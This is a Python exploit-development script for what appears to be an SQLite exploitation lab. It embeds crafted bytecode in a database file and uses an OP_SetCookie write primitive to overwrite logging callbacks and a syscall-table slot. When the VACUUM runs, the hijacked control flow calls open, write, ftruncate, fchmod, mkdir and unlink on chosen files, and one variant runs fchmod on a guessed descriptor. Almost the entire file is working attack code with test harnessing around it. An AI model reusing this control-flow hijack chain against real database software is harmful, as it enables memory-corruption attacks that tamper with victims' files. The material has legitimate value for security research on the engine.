#!/usr/bin/env python3
"""exp_fdcap.py - fdcap-lab: capture the fd returned by an open() stand-in
(through a 4-argument call) into a known BSS cell, then reuse that fd in a
following call of the SAME VACUUM.

Montage = agents/xlog-sqllog-chain-lab (payload 901 bytes in the aOp of the
hijacked Vdbe of ty_idx, entry pc=4; slots 0..7 = OP_Goto(8); slot 8 = pivot
OP_SetCookie P1=2 P2=301 -> MemPage.aData low32 = T-36; one SetCookie per
dword at T + 4*P2; SQL text written by SetCookie into nb_sql_text; OP_SqlExec
(sqlite3_exec on the VACUUM connection); OP_Halt).

New lab stand-ins (sim_fdcap.c):
  R        dispatcher: fn=[p+0x10], a0=[p+0x18], a1=[p+0x20];
           calls fn(a0, a1, x2, x3) then stores the 64-bit result at [p+0x28].
  open     nb_lab_open(path, flags, ...)      real open(path, flags, 0600)
  open1    nb_lab_open1(path, ...)            real open(path, O_RDWR|O_CREAT|O_TRUNC, 0600); a1..a3 ignored
  write    nb_lab_write(fd, buf, count, ...)  real write()
  ftrunc   nb_lab_ftruncate(fd, len, ...)     real ftruncate()
  fchmod   nb_lab_fchmod(fd, mode, ...)       real fchmod()
  close    nb_lab_close(fd, ...)              real close()
  mkdir    nb_lab_mkdir(path, mode, ...)      real mkdir()
  unlink   nb_lab_unlink(path, ...)           real unlink()

Variants:
  MA_<op>  xSqllog = R(open): call 1 inside OP_SqlExec opens the file "c2"
           (path at nb_sql_text+9) and stores fd at [A0+0x28]; Halt p1=11 p2=2
           -> xLog = T (unixClose) with pLogArg = P = A0-0x40:
           arg0=[P+0x68]=[A0+0x28]=fd, arg1=[P+0x58]=[A0+0x18]=pathptr
           -> aSyscall.munmap slot = <op>  =>  <op>(fd, pathptr, x2=zMsg).
  MB_<op>  xSqllog = R(open1): call 1 opens "c2" ignoring a1=[A0+0x20]=fn2 and
           stores fd at [A0+0x28]; Halt p1=11 p2=2 -> xLog = R with
           pLogArg = A0+0x10: fn2=[A0+0x20], a0=[A0+0x28]=fd, a1=[A0+0x30]=arg
           => fn2(fd, arg, zMsg, ...), result stored at [A0+0x38].
  D1mkdir  xSqllog = dispA: fn(a0=pathptr, a1=mode) = mkdir(path, 0700).
  D1unlink xSqllog = dispA: fn(a0=pathptr) = unlink(path) (file pre-created).
  D1fd     xSqllog = dispA: fn(a0=fd_guess, a1=mode) = fchmod(fd, mode).
"""
import argparse, os, re, shutil, stat, subprocess, sys
import common, gen_ff
import mkprog
from mkprog import op, check_framing

MARK_ARG = 0x1122334455667788
TEXT2 = 'SELECT 1;SELECT 2'
# text buffer layout: "SELECT 1\0" + 2-char relative path + "\0" = 3 dwords.
# deviates from TEXT2: a single successful statement is enough for 1 xSqllog call.
TEXT1 = 'SELECT 1'
PATH2 = 'c2'


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def check_budget(ndw, ntext):
    slots = 8 + 1 + ndw + ntext + 2
    return slots, slots <= 22


def make_prog(pa, writes, sql_text=None, halt_rc=0, halt_p2=0):
    """writes: list of (addr, dword).  sql_text: bytes or None (raw bytes written
    into nb_sql_text; the payload writes all dwords, including bytes after a
    NUL: sqlite3_exec only sees the part before the first NUL)."""
    T = pa['xlog']
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for (D, val) in writes:
        assert (D - T) % 4 == 0, (hex(D), hex(T))
        idx = (D - T) // 4
        assert -0x80000000 <= idx <= 0x7fffffff, (hex(D), idx)
        ops.append(op('SetCookie', p1=2, p2=idx, p3=bswap32(val)))
    ntext = 0
    if sql_text is not None:
        buf = pa['sql_text']
        sb = sql_text if isinstance(sql_text, bytes) else sql_text.encode('ascii')
        n4 = (len(sb) + 3) // 4
        ntext = n4
        sb = sb.ljust(n4 * 4, b'\x00')
        for k in range(n4):
            D = buf + 4 * k
            assert (D - T) % 4 == 0
            p2 = (D - T) // 4
            w = int.from_bytes(sb[4 * k:4 * k + 4], 'little')
            ops.append(op('SetCookie', p1=2, p2=p2, p3=bswap32(w)))
        ops.append(op('SqlExec', p1=0, p2=0, p3=0, p4type=-1, p4=buf))
    ops.append(op('Halt', p1=halt_rc, p2=halt_p2))
    return mkprog.make_payload(ops), len(writes), ntext


def text1_path():
    """'SELECT 1\\0' + PATH2 + '\\0' padded to 12 bytes (3 dwords)."""
    b = TEXT1.encode() + b'\x00' + PATH2.encode() + b'\x00'
    assert len(b) <= 12
    return b.ljust(12, b'\x00')


def run(tag, writes, sql_text=None, halt_rc=0, halt_p2=0, quiet=False, pre_files=None):
    pa = common.probe()
    pay, ndw, ntext = make_prog(pa, writes, sql_text, halt_rc=halt_rc, halt_p2=halt_p2)
    slots, okb = check_budget(ndw, ntext)
    ok, est, out = check_framing(pay)
    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    for name in ('c2', 'd3'):
        q = os.path.join(common.WORK, name)
        try:
            if os.path.isdir(q) and not os.path.islink(q):
                os.rmdir(q)
            else:
                os.remove(q)
        except FileNotFoundError:
            pass
    if pre_files:
        for name in pre_files:
            with open(os.path.join(common.WORK, name), 'wb') as f:
                f.write(b'pre-existing')
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_SQLLOG_TRACE='1', NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4')
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180, cwd=common.WORK)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    if not quiet:
        print('# %s: slots=%d/22 dwords=%d text=%d framing=%s est=%d exit=%d'
              % (tag, slots, ndw, ntext, ok, est, p.returncode))
        keys = ('NBSQL_TRACE', 'NBFC_', 'NBXSC_UNIXCLOSE', 'NBSEGV ')
        for l in (p.stdout + '\n' + p.stderr).splitlines():
            if any(k in l for k in keys):
                print(' ', l[:260])
    return p, pa, ok, slots, okb, ndw


def parse(tag):
    err = open(os.path.join(common.HERE, 'logs', '%s.err' % tag)).read()
    out = open(os.path.join(common.HERE, 'logs', '%s.out' % tag)).read()
    txt = out + '\n' + err
    d = {'txt': txt}
    for key, pat in (('trace', r'^NBSQL_TRACE .*$'), ('hooks', r'^NBSQL_HOOK .*$'),
                     ('dispr', r'^NBFC_DISPR .*$'), ('dispRret', r'^NBFC_DISPR_RET .*$'),
                     ('open', r'^NBFC_OPEN .*$'), ('open1', r'^NBFC_OPEN1 .*$'), ('creat', r'^NBFC_CREAT .*$'),
                     ('write', r'^NBFC_WRITE .*$'), ('trunc', r'^NBFC_FTRUNC .*$'),
                     ('chmod', r'^NBFC_FCHMOD .*$'), ('close', r'^NBFC_CLOSE .*$'),
                     ('mkdir', r'^NBFC_MKDIR .*$'), ('unlink', r'^NBFC_UNLINK .*$'),
                     ('dispa', r'^NBXSC_DISPA .*$'), ('unixclose', r'^NBXSC_UNIXCLOSE T .*$'),
                     ('call', r'^NBXSC_CALL .*$'), ('fds', r'^NBFC_FD .*$')):
        d[key] = re.findall(pat, txt, re.M)
    d['summary'] = [l for l in txt.splitlines() if l.startswith('NBFC_SUMMARY(')]
    d['xsum'] = [l for l in txt.splitlines() if l.startswith('NBXSC_SUMMARY(')]
    return d


# ------------------------------------------------------------------ variants
def writes_MA(pa, slotfn, flags=0x242, hook=True):
    T = pa['xlog']; A0 = pa['a0']; P = A0 - 0x40
    pathptr = pa['sql_text'] + 9
    w = [
        (pa['xsqllog'], pa['dispR']),      # xSqllog = S(R)   [T+0x10]
        (pa['psqllogarg'], A0),            # pSqllogArg = A0  [T+0x18]
        (A0 + 0x10, pa['open']),           # fn  = open
        (A0 + 0x18, pathptr),              # a0  = "c2" (nb_sql_text+9)
        (A0 + 0x20, flags),                # a1  = O_RDWR|O_CREAT|O_TRUNC
        (pa['plogarg'], P),                # xLog pLogArg = A0-0x40
        (pa['munmapslot'], slotfn),        # aSyscall.munmap slot = <op>
    ]
    if hook:
        w.append((T + 0x00, pa['unixclose']))   # xLog = S(T)  (written last)
    return w


def writes_MB(pa, fn2, arg2, fn1=None, hook=True):
    T = pa['xlog']; A0 = pa['a0']
    pathptr = pa['sql_text'] + 9
    w = [
        (pa['xsqllog'], pa['dispR']),      # xSqllog = S(R)
        (pa['psqllogarg'], A0),            # pSqllogArg = A0
        (A0 + 0x10, fn1 if fn1 is not None else pa['open1']),  # fn1 = open1/creat-like
        (A0 + 0x18, pathptr),              # a0  = "c2"
        (A0 + 0x20, fn2),                  # a1 (ignored by open1) = S(fn2)
        (A0 + 0x30, arg2),                 # arg2 for fn2 = [A0b+0x20], A0b=A0+0x10
        (pa['plogarg'], A0 + 0x10),        # xLog pLogArg = A0b
    ]
    if hook:
        w.append((T + 0x00, pa['dispR']))  # xLog = S(R) (written last)
    return w


def writes_D1(pa, fn, a0, a1):
    T = pa['xlog']; A0 = pa['a0']
    return [
        (pa['xsqllog'], pa['dispa']),
        (pa['psqllogarg'], A0),
        (A0 + 0x10, fn),
        (A0 + 0x18, a0),
        (A0 + 0x20, a1),
    ]


def fsize_mode(name):
    try:
        st = os.stat(os.path.join(common.WORK, name))
        return st.st_size, stat.S_IMODE(st.st_mode)
    except FileNotFoundError:
        return None, None


def cmd_MA(kind, tag=None, quiet=False, keep=False, halt_rc=11):
    pa = common.probe()
    tag = tag or ('MA_' + kind)
    slotfn = pa[kind]
    w = writes_MA(pa, slotfn)
    p, pa, okfr, slots, okb, nw = run(tag, w, text1_path(), halt_rc=halt_rc, halt_p2=2, quiet=quiet)
    d = parse(tag)
    size, mode = fsize_mode(PATH2)
    c2 = os.path.join(common.WORK, PATH2)
    content = b''
    if size is not None and size <= 1 << 20:
        try:
            content = open(c2, 'rb').read()
        except Exception:
            content = b''
    good = (okfr and slots <= 22 and len(d['open']) == 1 and len(d['dispr']) == 1
            and 'NBFC_SUMMARY' in d['txt'] and 'open=1' in (d['summary'][-1] if d['summary'] else ''))
    print('%-12s slots=%d/22 open=%d dispR=%d summary=%s' % (tag, slots, len(d['open']), len(d['dispr']),
          [x.split(' last_fd=')[0] for x in d['summary'][-1:]]))
    print('   file %s: exists=%s size=%s mode=%s head=%r' % (PATH2, size is not None, size,
          oct(mode) if mode is not None else None, content[:48]))
    if not keep:
        try:
            os.remove(c2)
        except FileNotFoundError:
            pass
    return good, d


def cmd_MB(kind, arg, tag=None, quiet=False, keep=False, fn1=None, halt_rc=11):
    pa = common.probe()
    tag = tag or ('MB_' + kind)
    w = writes_MB(pa, pa[kind], arg, fn1=fn1)
    p, pa, okfr, slots, okb, nw = run(tag, w, text1_path(), halt_rc=halt_rc, halt_p2=2, quiet=quiet)
    d = parse(tag)
    size, mode = fsize_mode(PATH2)
    print('%-12s slots=%d/22 open1=%d creat=%d dispR=%d summary=%s' % (tag, slots, len(d['open1']), len(d['creat']), len(d['dispr']),
          [x.split(' last_fd=')[0] for x in d['summary'][-1:]]))
    print('   file %s: exists=%s size=%s mode=%s' % (PATH2, size is not None, size,
          oct(mode) if mode is not None else None))
    if not keep:
        try:
            os.remove(os.path.join(common.WORK, PATH2))
        except FileNotFoundError:
            pass
    return (okfr and slots <= 22 and len(d['open1']) == 1 and len(d['dispr']) == 3), d


def cmd_D1(kind, quiet=False):
    pa = common.probe()
    A0 = pa['a0']
    pathptr = pa['sql_text'] + 9
    if kind == 'mkdir':
        tag = 'D1mkdir'
        w = writes_D1(pa, pa['mkdir'], pathptr, 0o300)
        text = TEXT1.encode() + b'\x00' + b'd3\x00'
        text = text.ljust(12, b'\x00')
        p, pa, okfr, slots, okb, nw = run(tag, w, text, quiet=quiet)
        d = parse(tag)
        d3 = os.path.join(common.WORK, 'd3')
        isdir = os.path.isdir(d3)
        mode = stat.S_IMODE(os.stat(d3).st_mode) if isdir else None
        good = (okfr and slots <= 22 and len(d['mkdir']) == 1 and ('mkdir=1' in d['summary'][-1])
                and isdir and mode == 0o300)
        print('%-12s slots=%d/22 mkdir=%d dir=%s mode=%s summary=%s' % (tag, slots, len(d['mkdir']),
              isdir, oct(mode) if mode is not None else None,
              [x.split(' last_fd=')[0] for x in d['summary'][-1:]]))
        if isdir:
            os.rmdir(d3)
        return good, d
    if kind == 'unlink':
        tag = 'D1unlink'
        w = writes_D1(pa, pa['unlink'], pathptr, 0)
        text = TEXT1.encode() + b'\x00' + b'd3\x00'
        text = text.ljust(12, b'\x00')
        p, pa, okfr, slots, okb, nw = run(tag, w, text, quiet=quiet, pre_files=['d3'])
        d = parse(tag)
        exists = os.path.exists(os.path.join(common.WORK, 'd3'))
        good = okfr and slots <= 22 and len(d['unlink']) == 1 and not exists
        print('%-12s slots=%d/22 unlink=%d exists_after=%s' % (tag, slots, len(d['unlink']), exists))
        return good, d
    if kind == 'fdguess':
        # D1 without fd capture: guess the fd number (lab: fd 4 = output db
        # opened RW by the VACUUM; observed in NBFC_FD lines) and call
        # fchmod(4, 0200) -> the output db file mode changes to 0200.
        tag = 'D1fdguess'
        w = writes_D1(pa, pa['fchmod'], 4, 0o200)
        p, pa, okfr, slots, okb, nw = run(tag, w, TEXT1, quiet=quiet)
        d = parse(tag)
        outdb = os.path.join(common.WORK, 'o%s.db' % tag)
        try:
            mode = stat.S_IMODE(os.stat(outdb).st_mode)
        except FileNotFoundError:
            mode = None
        good = okfr and slots <= 22 and len(d['chmod']) == 1 and ('chmod=1 c_rc=0' in d['summary'][-1])
        print('%-12s slots=%d/22 fchmod=%d %s outdb_mode=%s' % (tag, slots, len(d['chmod']),
              d['chmod'][0] if d['chmod'] else '', oct(mode) if mode is not None else None))
        if mode is not None:
            try:
                os.chmod(outdb, 0o600)
            except OSError:
                pass
        return good, d
    raise SystemExit('bad D1 kind')


def cmd_P2(quiet=False):
    """P2: 2 xSqllog calls, same R struct -> call 2 repeats call 1 (open twice,
    no fd reuse), the reason why the mixed xSqllog+xLog route is needed."""
    pa = common.probe()
    A0 = pa['a0']
    pathptr = pa['sql_text'] + 20
    sb = b'SELECT 1;SELECT 2\x00' + b'xx' + b'c2\x00'
    sb = sb.ljust((len(sb) + 3) // 4 * 4, b'\x00')
    w = [
        (pa['xsqllog'], pa['dispR']),
        (pa['psqllogarg'], A0),
        (A0 + 0x10, pa['open']),
        (A0 + 0x18, pathptr),
        (A0 + 0x20, 0x242),
    ]
    p, pa, okfr, slots, okb, nw = run('P2', w, sb, halt_rc=0, halt_p2=0, quiet=quiet)
    d = parse('P2')
    sm = d['summary'][-1] if d['summary'] else ''
    good = (okfr and slots <= 22 and len(d['open']) == 2 and len(d['dispr']) == 2
            and 'open=2' in sm and 'close=0' in sm)
    print('P2           slots=%d/22 open=%d dispR=%d summary=%s %s'
          % (slots, len(d['open']), len(d['dispr']), [x.split(' last_fd=')[0] for x in d['summary'][-1:]],
             'PASS' if good else 'FAIL'))
    try:
        os.remove(os.path.join(common.WORK, PATH2))
    except FileNotFoundError:
        pass
    return good, d


def repeat(name, n, arg=None):
    pa = common.probe()
    good = 0
    for i in range(n):
        tag = '%s_r%02d' % (name, i)
        if name.startswith('MA_'):
            kind = name[3:]
            w = writes_MA(pa, pa[kind])
            p, pa2, okfr, slots, okb, nw = run(tag, w, text1_path(), halt_rc=11, halt_p2=2, quiet=True)
            d = parse(tag)
            sz, _ = fsize_mode(PATH2)
            g = okfr and len(d['open']) == 1 and len(d['summary']) == 1 and ('open=1' in d['summary'][-1])
            if kind == 'close':
                g = g and 'close=1' in d['summary'][-1]
            if kind == 'ftrunc':
                g = g and 'ftrunc=1 t_rc=0' in d['summary'][-1]
            if kind == 'fchmod':
                g = g and 'fchmod=1 c_rc=0' in d['summary'][-1]
            if kind == 'write':
                g = g and 'write=1' in d['summary'][-1]
            try:
                os.remove(os.path.join(common.WORK, PATH2))
            except FileNotFoundError:
                pass
        elif name.startswith('MB_'):
            kind = name[3:]
            w = writes_MB(pa, pa[kind], arg)
            p, pa2, okfr, slots, okb, nw = run(tag, w, text1_path(), halt_rc=11, halt_p2=2, quiet=True)
            d = parse(tag)
            sm = d['summary'][-1] if d['summary'] else ''
            g = (okfr and slots <= 22 and len(d['open1']) == 1 and len(d['dispr']) == 3
                 and 'open1=1' in sm and (kind + '=2') in sm)
            if kind == 'ftrunc':
                sz, _ = fsize_mode(PATH2)
                g = g and (sz == 7)
            try:
                os.remove(os.path.join(common.WORK, PATH2))
            except FileNotFoundError:
                pass
        else:
            raise SystemExit('bad repeat ' + name)
        good += 1 if g else 0
    print('REPEAT %s: %d/%d PASS' % (name, good, n))
    return good == n


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('what', nargs='?', default='all',
                    choices=['all', 'MA', 'MB', 'D1', 'ctrl', 'rep'])
    a = ap.parse_args()
    if a.what in ('MA', 'all'):
        ok = True
        for k in ('close', 'ftrunc', 'fchmod', 'write'):
            ok &= cmd_MA(k)[0]
        if a.what == 'MA':
            sys.exit(0 if ok else 1)
    if a.what in ('MB', 'all'):
        ok = True
        ok &= cmd_MB('ftrunc', 7)[0]
        ok &= cmd_MB('fchmod', 0o200)[0]
        ok &= cmd_MB('close', 0)[0]
        ok &= cmd_MB('write', common.probe()['sql_text'])[0]
        if a.what == 'MB':
            sys.exit(0 if ok else 1)
    if a.what in ('D1', 'all'):
        ok = True
        ok &= cmd_D1('mkdir')[0]
        ok &= cmd_D1('unlink')[0]
        ok &= cmd_D1('fdguess')[0]
        ok &= cmd_P2()[0]
        if a.what == 'D1':
            sys.exit(0 if ok else 1)
    if a.what in ('ctrl', 'all'):
        ok = True
        pa = common.probe()
        # MA_ctrl: same payload as MA_close but xLog left NULL -> no T call, no close(fd)
        w = writes_MA(pa, pa['close'], hook=False)
        p, pa2, okfr, slots, okb, nw = run('MA_ctrl', w, text1_path(), halt_rc=11, halt_p2=2, quiet=True)
        d = parse('MA_ctrl')
        sz, _ = fsize_mode(PATH2)
        okc = (okfr and slots <= 22 and len(d['open']) == 1 and len(d['close']) == 0
               and 'close=0' in d['summary'][-1] and sz == 0)
        print('MA_ctrl      slots=%d/22 open=%d close=%d size=%s (expected 1, 0, 0) %s'
              % (slots, len(d['open']), len(d['close']), sz, 'PASS' if okc else 'FAIL'))
        try:
            os.remove(os.path.join(common.WORK, PATH2))
        except FileNotFoundError:
            pass
        ok &= okc
        # MB_ctrl: same payload as MB_ftrunc but xLog left NULL -> only the capture call
        w = writes_MB(pa, pa['ftrunc'], 7, hook=False)
        p, pa2, okfr, slots, okb, nw = run('MB_ctrl', w, text1_path(), halt_rc=11, halt_p2=2, quiet=True)
        d = parse('MB_ctrl')
        sz, _ = fsize_mode(PATH2)
        okm = (okfr and slots <= 22 and len(d['open1']) == 1 and len(d['dispr']) == 1
               and len(d['trunc']) == 0 and 'ftrunc=0' in d['summary'][-1] and sz == 0)
        print('MB_ctrl      slots=%d/22 open1=%d dispR=%d ftrunc=%d size=%s (expected 1, 1, 0, 0) %s'
              % (slots, len(d['open1']), len(d['dispr']), len(d['trunc']), sz, 'PASS' if okm else 'FAIL'))
        try:
            os.remove(os.path.join(common.WORK, PATH2))
        except FileNotFoundError:
            pass
        ok &= okm
        # MBc_ftrunc: fn1 = creat-like (path, mode): the pointer in a1 is used as mode
        g, d = cmd_MB('ftrunc', 7, tag='MBc_ftrunc', fn1=pa['creat'], keep=True, quiet=True)
        sz, mode = fsize_mode(PATH2)
        okx = (len(d['creat']) == 1 and len(d['dispr']) == 3 and 'ftrunc=2' in d['summary'][-1] and sz == 7)
        print('MBc_ftrunc   slots=22/22 creat=%d dispR=%d ftrunc=%d size=%s mode=%s %s'
              % (len(d['creat']), len(d['dispr']), len(d['trunc']), sz,
                 oct(mode) if mode is not None else None, 'PASS' if okx else 'FAIL'))
        try:
            os.remove(os.path.join(common.WORK, PATH2))
        except FileNotFoundError:
            pass
        ok &= okx
        if a.what == 'ctrl':
            sys.exit(0 if ok else 1)
    if a.what in ('rep', 'all'):
        ok = True
        ok &= repeat('MA_close', 12)
        ok &= repeat('MA_write', 12)
        ok &= repeat('MB_ftrunc', 12, 7)
        ok &= repeat('MB_fchmod', 12, 0o200)
        ok &= repeat('MB_close', 12, 0)
        print('ALL %s' % ('PASS' if ok else 'FAIL'))
        sys.exit(0 if ok else 1)
